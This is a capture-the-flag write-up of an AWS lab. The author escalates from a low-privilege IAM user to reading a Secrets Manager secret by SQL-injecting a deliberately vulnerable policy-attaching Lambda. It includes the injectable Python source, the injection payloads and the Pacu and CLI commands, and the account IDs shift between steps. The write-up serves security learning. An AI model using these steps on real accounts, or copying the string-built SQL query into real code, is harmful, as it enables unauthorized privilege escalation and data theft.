# Challenge Lab Name: `Lambda SQLi PrivEsc to Access Secret`
<details open>
<summary><b>Scenario & Overview</b></summary>

> **Platform:** <a href="https://cybr.com" target="_blank" title="Open Cybr Labs Platform"><img src="https://img.shields.io/badge/Cybr_Labs_↗-181717?style=flat&logo=pwnedlabs&logoColor=white" style="vertical-align: middle; height: 20px;" alt="Cybr Labs Platform Link"></a> &nbsp;
>
> This is a capture-the-flag challenge. It is based on a real privilege-escalation scenario from a Pacu and CloudGoat course, but we changed it slightly so you can prove your understanding and capture the flag without a step-by-step guide. You start as a low-privilege IAM user, and somewhere in the account a Lambda function attaches managed policies to users. Your goal is to escalate your access and read a protected secret. You can use either Pacu or the AWS CLI. You capture the flag when you can read the vault-password value in plaintext from AWS Secrets Manager. This runs in a real AWS account, so take your time to explore.

</details>

<details open>
<summary><b>Initial Access</b></summary>

For initial access I was given an AWS access key and secret key. I created an AWS profile called **lambda** using the command `aws configure --profile lambda`. For the default region I entered **us-east-1** and the default output format as **json**. From here I went ahead and checked what identity belonged to these credentials by running the command below. 

```bash
└─$ aws sts get-caller-identity --profile lambda
{
    "UserId": "AIDAT4L3OXXN35CK3JVKM",
    "Account": "267083759067",
    "Arn": "arn:aws:iam::267083759067:user/lambda-sqli-privesc-secret-user"
}
```

From the command output I could see that I was the IAM user **lambda-sqli-privesc-secret-user**. The next step was to set up a Pacu session so that I could easily enumerate what permissions my initial access credentials had. 

</details>

<details open>
<summary><b>Enumeration Using Pacu</b></summary>

[Pacu](https://github.com/RhinoSecurityLabs/pacu) is an open-source AWS exploitation framework which allows security testers to enumerate, exploit, and more against cloud environments. After running the `pacu` command I set up a session called **lambda**. Once in the session I imported the AWS profile created earlier using the command `import_keys lambda`. The imported keys would let Pacu know that these are the credentials to use when running any of the modules. 

The first command I ran to start enumerating for permissions was `run iam__bruteforce_permissions --region us-east-1`. The **iam__bruteforce_permissions** module will automatically find what permissions the IAM user has by running through all possible API calls of supported services. Information about a specific module can be found by running `help [module_name]`. 

Once the module finished I went ahead and ran another enumeration module called **iam__enum_users_roles_policies_groups**. This module would help to find information on all users, roles, and more in the AWS account attached to the initial access IAM user. 

```bash
Pacu (lambda:imported-lambda) > run iam__enum_users_roles_policies_groups
  Running module iam__enum_users_roles_policies_groups...
[iam__enum_users_roles_policies_groups] Found 1 users
[iam__enum_users_roles_policies_groups] Found 20 roles
[iam__enum_users_roles_policies_groups] Found 3 policies
[iam__enum_users_roles_policies_groups] No Groups Found
[iam__enum_users_roles_policies_groups]   FAILURE: MISSING NEEDED PERMISSIONS
[iam__enum_users_roles_policies_groups] iam__enum_users_roles_policies_groups completed.

[iam__enum_users_roles_policies_groups] MODULE SUMMARY:

  1 Users Enumerated
  20 Roles Enumerated
  3 Policies Enumerated
  0 Groups Enumerated
  IAM resources saved in Pacu database.
```

With the module summary outputted, I could see that there were multiple roles and policies attached to the AWS account. The next step I made was using the **iam__enum_permissions** module, which would provide a confirmed list of IAM permissions for users/roles in the AWS account. It's important to note that before running this module, it was a prerequisite to run the **iam__enum_users_roles_policies_groups** module beforehand, which I did. 

```bash
Pacu (lambda:imported-lambda) > run iam__enum_permissions 
  Running module iam__enum_permissions...
[iam__enum_permissions] Confirming permissions for users:
[iam__enum_permissions]   lambda-sqli-privesc-secret-user...
[iam__enum_permissions]     List groups for user failed
[iam__enum_permissions]       FAILURE: MISSING REQUIRED AWS PERMISSIONS
[iam__enum_permissions]     Confirmed Permissions for lambda-sqli-privesc-secret-user
[iam__enum_permissions] iam__enum_permissions completed.

[iam__enum_permissions] MODULE SUMMARY:

   0 Confirmed permissions for 0 user(s).
   0 Confirmed permissions for 0 role(s).
  21 Unconfirmed permissions for user: lambda-sqli-privesc-secret-user.
   0 Unconfirmed permissions for 0 role(s).
Type 'whoami' to see detailed list of permissions.
```

Now that I ran the modules which enumerated for all possible permissions, I ran `whoami` to list them. The most important permission I found from the list shown below was that the IAM user **lambda-sqli-privesc-secret-user** was allowed to assume the IAM role **invoker-lambda-sqli-privesc-secret**. Knowing this I wanted to see what permissions the IAM role had. 

<details open>
<summary><b>Pacu `whoami` Output</b></summary>

```bash
Pacu (lambda:imported-lambda) > whoami
{
  "UserName": "lambda-sqli-privesc-secret-user",
  "RoleName": null,
  "Arn": "arn:aws:iam::729147110720:user/lambda-sqli-privesc-secret-user",
  "AccountId": "729147110720",
  "UserId": "AIDA2TREN6VAGO3PIFOUE",
  "Roles": null,
  "Groups": [],
  "Policies": [
    {
      "PolicyName": "lambda-sqli-privesc-secret-user",
      "PolicyArn": "arn:aws:iam::729147110720:policy/lambda-sqli-privesc-secret-user"
    }
  ],
  "AccessKeyId": "AKIA2TREN6VAOD6WVDB7",
  "SecretAccessKey": "P8WdIoq5nADuis9PzBj3********************",
  "SessionToken": null,
  "KeyAlias": "imported-lambda",
  "PermissionsConfirmed": false,
  "Permissions": {
    "Allow": {
      "sts:assumerole": {
        "Resources": [
          "arn:aws:iam::729147110720:role/invoker-lambda-sqli-privesc-secret"
        ]
      },
      "iam:listattachedgrouppolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:listusers": {
        "Resources": [
          "*"
        ]
      },
      "iam:getrole": {
        "Resources": [
          "*"
        ]
      },
      "iam:listattachedrolepolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:getpolicy": {
        "Resources": [
          "*"
        ]
      },
      "iam:listattacheduserpolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:getuserpolicy": {
        "Resources": [
          "*"
        ]
      },
      "iam:listroles": {
        "Resources": [
          "*"
        ]
      },
      "iam:getpolicyversion": {
        "Resources": [
          "*"
        ]
      },
      "iam:getuser": {
        "Resources": [
          "*"
        ]
      },
      "iam:listentitiesforpolicy": {
        "Resources": [
          "*"
        ]
      },
      "iam:listuserpolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:listpoliciesgrantingserviceaccess": {
        "Resources": [
          "*"
        ]
      },
      "iam:listrolepolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:listpolicyversions": {
        "Resources": [
          "*"
        ]
      },
      "iam:getrolepolicy": {
        "Resources": [
          "*"
        ]
      },
      "iam:listpolicies": {
        "Resources": [
          "*"
        ]
      },
      "iam:simulatecustompolicy": {
        "Resources": [
          "arn:aws:iam::729147110720:policy/lambda-sqli-privesc-secret-policyforuser",
          "arn:aws:iam::729147110720:user/lambda-sqli-privesc-secret-user"
        ]
      },
      "iam:listaccesskeys": {
        "Resources": [
          "arn:aws:iam::729147110720:policy/lambda-sqli-privesc-secret-policyforuser",
          "arn:aws:iam::729147110720:user/lambda-sqli-privesc-secret-user"
        ]
      },
      "iam:simulateprincipalpolicy": {
        "Resources": [
          "arn:aws:iam::729147110720:policy/lambda-sqli-privesc-secret-policyforuser",
          "arn:aws:iam::729147110720:user/lambda-sqli-privesc-secret-user"
        ]
      }
    },
    "Deny": {}
  }
}
```

</details>

Since I knew that I had permission to assume the IAM role **invoker-lambda-sqli-privesc-secret** I checked to see what policies were attached to it. By running the command below I could see that there was an inline policy attached to the IAM role called **lambda-sqli-privesc-secret-policy**. 

```bash
└─$ aws iam list-role-policies --role-name invoker-lambda-sqli-privesc-secret --profile lambda
{
    "PolicyNames": [
        "lambda-sqli-privesc-secret-policy"
    ]
}
```

To check what exact statements were in the policy **invoker-lambda-sqli-privesc-secret** I ran the command below. From the output I could see a few permissions that would allow me to interact with the Lambda service. The [AWS Lambda](https://docs.aws.amazon.com/lambda/) is a compute service that allows developers to run code without the hassle of provisioning or managing servers. Looking closer into the policy statements I could see that once I assume the IAM role I would be able to invoke the AWS Lambda function **Vulnerable-lambda-sqli-privesc-secret**. 

```bash
└─$ aws iam get-role-policy --policy-name lambda-sqli-privesc-secret-policy --role-name invoker-lambda-sqli-privesc-secret --profile lambda
{
    "RoleName": "invoker-lambda-sqli-privesc-secret",
    "PolicyName": "lambda-sqli-privesc-secret-policy",
    "PolicyDocument": {
        "Version": "2012-10-17",
        "Statement": [
            {
                "Action": [
                    "lambda:ListFunctionEventInvokeConfigs",
                    "lambda:InvokeFunction",
                    "lambda:ListTags",
                    "lambda:GetFunction",
                    "lambda:GetPolicy"
                ],
                "Effect": "Allow",
                "Resource": [
                    "arn:aws:lambda:us-east-1:729147110720:function:Vulnerable-lambda-sqli-privesc-secret"
                ],
                "Sid": ""
            },
            {
                "Action": [
                    "lambda:ListFunctions",
                    "iam:ListAttachedGroupPolicies",
                    "iam:ListAttachedRolePolicies",
                    "iam:ListAttachedUserPolicies",
                    "iam:ListEntitiesForPolicy",
                    "iam:ListPolicies",
                    "iam:ListPoliciesGrantingServiceAccess",
                    "iam:ListPolicyVersions",
                    "iam:ListRolePolicies",
                    "iam:ListRoles",
                    "iam:ListUserPolicies",
                    "iam:ListUsers",
                    "iam:ListAttachedGroupPolicies",
                    "iam:GetPolicy",
                    "iam:GetPolicyVersion",
                    "iam:GetRole",
                    "iam:GetRolePolicy",
                    "iam:GetUser",
                    "iam:GetUserPolicy"
                ],
                "Effect": "Allow",
                "Resource": "*",
                "Sid": ""
            }
        ]
    }
}
```

</details>


<details open>
<summary><b>Assuming IAM Role `invoker-lambda-sqli-privesc-secret`</b></summary>


Knowing that I had a few more escalated privileges with the IAM role **invoker-lambda-sqli-privesc-secret** I went ahead and assumed it using the command below. The output displayed temporary credentials that I could store into an AWS profile, and use to perform various Lambda actions. 

```bash
└─$ aws sts assume-role --role-arn arn:aws:iam::267083759067:role/invoker-lambda-sqli-privesc-secret --role-session-name Invoker --profile lambda
{
    "Credentials": {
        "AccessKeyId": "ASIA**********M",
        "SecretAccessKey": "bR**********/1Q",
        "SessionToken": "IQ****************AsTS",
        "Expiration": "2026-12-11T07:20:07+00:00"
    },
    "AssumedRoleUser": {
        "AssumedRoleId": "AROAT4L3OXXN7G7EM3RZJ:Invoker",
        "Arn": "arn:aws:sts::729147110720:assumed-role/invoker-lambda-sqli-privesc-secret/Invoker"
    },
    "PackedPolicySize": 17,
    "SessionTokenUtilization": 17,
    "SessionTokenSize": 720
}
```

I stored the temporary credentials in an AWS profile called **invoker** with the role session name **Invoker**. I also used the same default region and default output format as the initial access profile created earlier. 

```bash
└─$ aws sts get-caller-identity --profile invoker
{
    "UserId": "AROA2TREN6VAFL7NZZTZL:Invoker",
    "Account": "729147110720",
    "Arn": "arn:aws:sts::729147110720:assumed-role/invoker-lambda-sqli-privesc-secret/Invoker"
}
```

</details>

<details open>
<summary><b>Exploitating Lambda Function **Vulnerable-lambda-sqli-privesc-secret**</b></summary>

With the IAM role permissions stored in an AWS profile, I went ahead and ran the command below which listed Lambda functions I could view. From the output I could see the Lambda function **Vulnerable-lambda-sqli-privesc-secret** which was noted earlier. In the function's description I could see that this speciifc function, when invoked, would apply a managed policy to the user of my choice, as long as the database storing these policies allowed to do so. 

```bash
└─$ aws lambda list-functions --profile invoker 
{
    "Functions": [
        {
            "FunctionName": "Vulnerable-lambda-sqli-privesc-secret",
            "FunctionArn": "arn:aws:lambda:us-east-1:729147110720:function:Vulnerable-lambda-sqli-privesc-secret",
            "Runtime": "python3.13",
            "Role": "arn:aws:iam::729147110720:role/lambda-sqli-privesc-secret_applier",
            "Handler": "main.handler",
            "CodeSize": 927,
            "Description": "This function will apply a managed policy to the user of your choice, so long as the database says that it's okay...",
            "Timeout": 5,
            "MemorySize": 128,
            "LastModified": "2026-12-11T16:04:19.308+0000",
            "CodeSha256": "LOyy36Yem8XP6dK2dXdi50ClkZsC0Q04ipUsWxFyhzo=",
            "Version": "$LATEST",
            "Environment": {
                "Variables": {
                    "ACCOUNT_ID": "729147110720"
                }
            },
            "TracingConfig": {
                "Mode": "PassThrough"
            },
            "RevisionId": "db868597-6a82-4df3-a6e9-5dca83009e68",
            "PackageType": "Zip",
            "Architectures": [
                "x86_64"
            ],
            "EphemeralStorage": {
                "Size": 512
            },
            "SnapStart": {
                "ApplyOn": "None",
                "OptimizationStatus": "Off"
            },
            "LoggingConfig": {
                "LogFormat": "Text",
                "LogGroup": "/aws/lambda/Vulnerable-lambda-sqli-privesc-secret"
            }
        }
    ]
}
```

To understand how the Lambda function worked I ran the command below which contained the URL to download the source code of the function **Vulnerable-lambda-sqli-privesc-secret**. Clicking on the URL link it automatically downloaded the source code as a ZIP file, which I unzipped with the `unzip` command. This showed me the Lambda function only used one file to operate, which was `main.py`. 

```bash
└─$ aws lambda get-function --function-name Vulnerable-lambda-sqli-privesc-secret --profile invoker
{
    "Configuration": {
        "FunctionName": "Vulnerable-lambda-sqli-privesc-secret",
        "FunctionArn": "arn:aws:lambda:us-east-1:729147110720:function:Vulnerable-lambda-sqli-privesc-secret",
        "Runtime": "python3.13",
        "Role": "arn:aws:iam::729147110720:role/lambda-sqli-privesc-secret_applier",
        "Handler": "main.handler",
        "CodeSize": 927,
        "Description": "This function will apply a managed policy to the user of your choice, so long as the database says that it's okay...",
        "Timeout": 5,
        "MemorySize": 128,
        "LastModified": "2026-12-11T16:04:19.308+0000",
        "CodeSha256": "LOyy36Yem8XP6dK2dXdi50ClkZsC0Q04ipUsWxFyhzo=",
        "Version": "$LATEST",
        "Environment": {
            "Variables": {
                "ACCOUNT_ID": "729147110720"
            }
        },
        "TracingConfig": {
            "Mode": "PassThrough"
        },
        "RevisionId": "db868597-6a82-4df3-a6e9-5dca83009e68",
        "State": "Active",
        "LastUpdateStatus": "Successful",
        "PackageType": "Zip",
        "Architectures": [
            "x86_64"
        ],
        "EphemeralStorage": {
            "Size": 512
        },
        "SnapStart": {
            "ApplyOn": "None",
            "OptimizationStatus": "Off"
        },
        "RuntimeVersionConfig": {
            "RuntimeVersionArn": "arn:aws:lambda:us-east-1::runtime:94107394b7943d336b78c01af71e42f453f8186ba74ab877f115e1908ea07783"
        },
        "LoggingConfig": {
            "LogFormat": "Text",
            "LogGroup": "/aws/lambda/Vulnerable-lambda-sqli-privesc-secret"
        }
    },
    "Code": {
        "RepositoryType": "S3",
        "Location": "https://prod-04-2014-tasks.s3.us-east-1.amazonaws.com/snapshots/729147110720/Vulnerable-lambda-sqli-privesc-secret-e57b0535-ba8f-4abf-9045-c351917f97ce?versionId=UpXxWNpELc************************caec533b"
    },
    "Tags": {
        "Lifetime": "Temporary",
        "Owner": "LabsTeam",
        "Description": "Policy-applier Lambda with a SQL injection flaw in its policy approval check",
        "Organization": "cybr",
        "CostCenter": "Labs",
        "LabScenario": "lambda-sqli-privesc-secret",
        "Environment": "LabAccount",
        "Name": "Vulnerable-lambda-sqli-privesc-secret"
    }
}
```

I could now view the source code of the Lambda function **Vulnerable-lambda-sqli-privesc-secret**, which is shown below. 

Key points about the source code: 
- The `IAM` service was being called in this function to allow a managed policy to be attached to an IAM user.
- A SQL database was being created in memory with a table `policies`
  - The table had an entry with `policy_name` **SecretAccessPolicy** and the `public` value of **False**
- The SQL statement `select policy_name from policies where policy_name='{policy}' and public='True` was being used to attach the managed policy to the IAM user

From here, it looked like I could abuse the SQL statement found in the Lambda function with an injection, an [SQLi](https://portswigger.net/web-security/sql-injection). The plan was now to create an injection that would change the value of `public` to **True** for the managed policy **SecretAccessPolicy**, which would then attach to the IAM user when executed. 

```python        
import boto3
import os
import sqlite3

account_id = os.environ['ACCOUNT_ID']

iam_client = boto3.client('iam')

# The policies table originally lived in a bundled SQLite database named
# my_database.db with a single row: SecretAccessPolicy marked public='False'.
# It is recreated here in memory so the function needs no bundled data.
db = sqlite3.connect(":memory:", check_same_thread=False)
db.row_factory = sqlite3.Row
db.execute("CREATE TABLE [policies] (\n   [policy_name] TEXT,\n   [public] TEXT\n)")
db.execute("INSERT INTO policies (policy_name, public) VALUES ('SecretAccessPolicy', 'False')")
db.commit()


def handler(event, context):
    target_policys = event['policy_names']
    user_name = event['user_name']
    print(f"target policys are : {target_policys}")

    for policy in target_policys:
        statement_returns_valid_policy = False
        statement = f"select policy_name from policies where policy_name='{policy}' and public='True'"
        for row in db.execute(statement):
            statement_returns_valid_policy = True
            print(f"applying {row['policy_name']} to {user_name}")
            response = iam_client.attach_user_policy(
                UserName=user_name,
                PolicyArn=f"arn:aws:iam::{account_id}:policy/{row['policy_name']}"
            )
            print("result: " + str(response['ResponseMetadata']['HTTPStatusCode']))

        if not statement_returns_valid_policy:
            invalid_policy_statement = f"{policy} is not an approved policy, please only choose from approved " \
                                       f"policies and don't cheat. :) "
            print(invalid_policy_statement)
            return invalid_policy_statement

    return "Policy was applied successfully."
```


I attempted multiple tries when invoking the Lambda function with the correct payload, but kept getting a few errors. After many iterations and function errors when executing, I found I needed to be including into the payload:
- The `policy_names` and a policy inside the `policies` table called **SecretAccessPolicy**
- The `user_name` which will be the user I want to give access to, the inital access IAM user `lambda-sqli-privesc-secret-user`
- Include the flag `--cli-binary-format raw-in-base64-out` since the payload is not encoded with base64

I also had the wrong formatting inside the payload. The payload I originally was using was `--payload '{"policy_names":"SecretAccessPolicy","user_name":"lambda-sqli-privesc-secret-user"}'`, which was skipping over the full policy name. I fixed this issue by including brackets outside of the **SecretAccessPolicy**, which gave me a successful Lambda function execution and output message. 

```bash
└─$ aws lambda invoke --function-name Vulnerable-lambda-sqli-privesc-secret --profile invoker output.json --payload '{"policy_names":["SecretAccessPolicy"],"user_name":"lambda-sqli-privesc-secret-user"}'  --cli-binary-format raw-in-base64-out
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
...
...
...
└─$ cat output.json
"SecretAccessPolicy is not an approved policy, please only choose from approved policies and don't cheat. :) " 
```

With the Lambda function finally executing correctly, it was time to include the SQL injection that would change the `public` value for the **SecretAccessPolicy** to **True**. It wasn't until a few tries and iterations that I was confident I had the correct payload but the output message was telling me otherwise, basically letting me know that the `public` value did not change. So it wasn't until I read this [writeup](https://dev.to/davidonlinearchive/lab-lambda-sqli-privesc-to-access-secret-2o03) that I was able to get the response I was looking for. I found from David Disu that I would be able to successfully execute this payload inside a file instead of making a one-liner for the `--payload` flag. 

So instead of using this long command shown below...
```bash
aws lambda invoke --function-name Vulnerable-lambda-sqli-privesc-secret --cli-binary-format raw-in-base64-out --payload '{"policy_names":["SecretAccessPolicy' OR 1=1 ---"],"user_name":"lambda-sqli-privesc-secret-user"}' response.json --profile invoker
```

I went ahead and created a file called `sqli_payload.json` and copy and pasted the payload inside, which is shown below. 

```json
{
  "policy_names": [
    "SecretAccessPolicy' OR 1=1 ---"
  ],
  "user_name": "lambda-sqli-privesc-secret-user"
}
```

With the payload file created I went ahead and ran the command below, directing the payload to use the file `sqli_payload.json`. From the output I could see that the function executed correctly, and when viewing the response output I saw that the policy **SecretAccessPolicy** was applied to the IAM user **lambda-sqli-privesc-secret-user**. 

```bash
└─$ aws lambda invoke --function-name Vulnerable-lambda-sqli-privesc-secret --cli-binary-format raw-in-base64-out  --payload fileb://sqli_payload.json  response.json --profile invoker 
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
...
...
...  
└─$ cat response.json 
"Policy was applied successfully"
```

I could double check that the policy was now attached to the IAM user by running the command below. And in the output I could see that the **SecretAccessPolicy** was listed in the attached policies for the IAM user **lambda-sqli-privesc-secret-user**. 

```bash        
┌──(nicolas㉿kali)-[~/Documents/Cybr/Lambda/SQLiPrivEsc]
└─$ aws iam list-attached-user-policies --user-name lambda-sqli-privesc-secret-user --profile lambda 
{
    "AttachedPolicies": [
        {
            "PolicyName": "SecretAccessPolicy",
            "PolicyArn": "arn:aws:iam::752575507661:policy/SecretAccessPolicy"
        },
        {
            "PolicyName": "lambda-sqli-privesc-secret-user",
            "PolicyArn": "arn:aws:iam::752575507661:policy/lambda-sqli-privesc-secret-user"
        }
    ]
}
```

With the policy now attached I could view the statements inside by first checking the `DefaultVersionId` and then using that to see the policy statements.

```bash
└─$ aws iam get-policy --policy-arn arn:aws:iam::752575507661:policy/SecretAccessPolicy --profile lambda
{
    "Policy": {
        "PolicyName": "SecretAccessPolicy",
        "PolicyId": "ANPASBHABBFDAMRPVZZS4",
        "Arn": "arn:aws:iam::752575507661:policy/SecretAccessPolicy",
        "Path": "/",
        "DefaultVersionId": "v1",
        "AttachmentCount": 1,
        "PermissionsBoundaryUsageCount": 0,
        "IsAttachable": true,
        "Description": "Policy for accessing a special secret in Secrets Manager",
        "CreateDate": "2026-12-13T21:24:43+00:00",
        "UpdateDate": "2026-12-13T21:24:43+00:00",
        "Tags": [
            {
                "Key": "Lifetime",
                "Value": "Temporary"
            },
            {
                "Key": "Owner",
                "Value": "LabsTeam"
            },
            {
                "Key": "Description",
                "Value": "Policy for accessing a special secret in Secrets Manager"
            },
            {
                "Key": "Organization",
                "Value": "cybr"
            },
            {
                "Key": "CostCenter",
                "Value": "Labs"
            },
            {
                "Key": "LabScenario",
                "Value": "lambda-sqli-privesc-secret"
            },
            {
                "Key": "Environment",
                "Value": "LabAccount"
            },
            {
                "Key": "Name",
                "Value": "SecretAccessPolicy"
            }
        ]
    }
}
```

From the output shown below, viewing the policy statements inside the policy **SecretAccessPolicy**, I could see I had permission to now get secrets from the AWS Secrets Manager. With these new permissions I went ahead and went back to my Pacu session to automate finding secret values. 

```bash
└─$ aws iam get-policy-version --policy-arn arn:aws:iam::752575507661:policy/SecretAccessPolicy --version-id v1 --profile lambda
{
    "PolicyVersion": {
        "Document": {
            "Statement": [
                {
                    "Action": [
                        "secretsmanager:GetSecretValue",
                        "secretsmanager:ListSecretVersionIds",
                        "secretsmanager:GetResourcePolicy",
                        "secretsmanager:DescribeSecret"
                    ],
                    "Effect": "Allow",
                    "Resource": "arn:aws:secretsmanager:us-east-1:752575507661:secret:lambda-sqli-privesc-secret-final_flag*"
                },
                {
                    "Action": "secretsmanager:ListSecrets",
                    "Effect": "Allow",
                    "Resource": "*"
                }
            ],
            "Version": "2012-10-17"
        },
        "VersionId": "v1",
        "IsDefaultVersion": true,
        "CreateDate": "2026-12-13T21:24:43+00:00"
    }
}
```

From the Pacu output, I now could view the secret value for the secret **lambda-sqli-privesc-secret-final_flag**. Since this is a challenge lab I won't be showing the actual secret, but you would be able to view it following the directory shown below. 

```bash
Pacu (lambda:imported-lambda) > run secrets__enum --regions us-east-1 --secrets-manager 
  Running module secrets__enum...
[secrets__enum] Starting region us-east-1...
[secrets__enum]  Found secret: lambda-sqli-privesc-secret-final_flag
[secrets__enum] Probing Secret: lambda-sqli-privesc-secret-final_flag
[secrets__enum] secrets__enum completed.

[secrets__enum] MODULE SUMMARY:

    1 Secret(s) were found in AWS secretsmanager
'    0 Parameter(s) were found in AWS Systems Manager Parameter Store    
    Check ~/.local/share/pacu/<session name>/downloads/secrets/ to get the values
```

</details>

<details open>
<summary><b>Can I Add the `AdministratorAccess` Policy to the Initial Access IAM User</b></summary>

Now after being able to attach the `SecretAccessPolicy` policy to the initial access IAM user, I wanted to see if I would be able to attach the `AdministratorAccess` policy too. After a couple of tries and iterations, I used the payload shown below. 

```json
{
  "policy_names": [
    "SecretAccessPolicy' OR 1=1 ---; insert into policies (policy_name, public) Values (AdministratorAccess, True)",
    "AdministratorAccess' OR 1=1 ---"
  ],
  "user_name": "lambda-sqli-privesc-secret-user"
}
```

The result after invoking the Lambda function with the new payload was an output letting me know that it executed succesfully and a message that the policy was attached. Although I got these responses, when I checked that the policy was attached to the IAM user I found that it actually wasn't. My assumption of why this didn't work was because of an AWS Organization [Service Control Policy](https://docs.aws.amazon.com/organizations/latest/userguide/orgs_manage_policies_scps.html) restricting me from adding the `AdministratorAccess` policy to the initial IAM user. 

```bash
└─$ aws lambda invoke --function-name Vulnerable-lambda-sqli-privesc-secret --cli-binary-format raw-in-base64-out  --payload fileb://sqli_payload.json  response.json --profile invoker
{
    "StatusCode": 200,
    "ExecutedVersion": "$LATEST"
}
...
...    
...                                                                                          
└─$ cat response.json 
"Policy was applied successfully."    
...
...        
...                                                                                         
└─$ aws iam list-attached-user-policies --user-name lambda-sqli-privesc-secret-user --profile lambda 
{
    "AttachedPolicies": [
        {
            "PolicyName": "SecretAccessPolicy",
            "PolicyArn": "arn:aws:iam::593708788398:policy/SecretAccessPolicy"
        },
        {
            "PolicyName": "lambda-sqli-privesc-secret-user",
            "PolicyArn": "arn:aws:iam::593708788398:policy/lambda-sqli-privesc-secret-user"
        }
    ]
}  
```

</details>


<details open>
<summary><b>Impact & Reflection</b></summary>

This lab showed me how a vulnerable Lambda function could allow an IAM user to escalate their privileges with SQL injection. I struggled a lot while working through this lab but I would say it taught me a lot. Now imagining that this was a real pentest and the database contained customer information, I could possibly have listed the contents of the table containing that sensitive information. Another possibility is that the there were no restrictions when viewing the AWS Secrets Manager, and that could have possibly led to more privilege escalation. 

A lot of the security mechanisms for AWS environments comes from controlling identity and access management. Here I saw that improper user input for an SQL database created in memory allowed me to access the AWS Secrets Manager. So I would say it also really is a combination of best practices with software that is running in an AWS environment and also IAM. If I had not been able to assume the role which allowed me to access the Lambda function this attack path would have been voided. Or if there were proper user input controls in place I would also not have been able to view the AWS Secrets Manager.

</details>



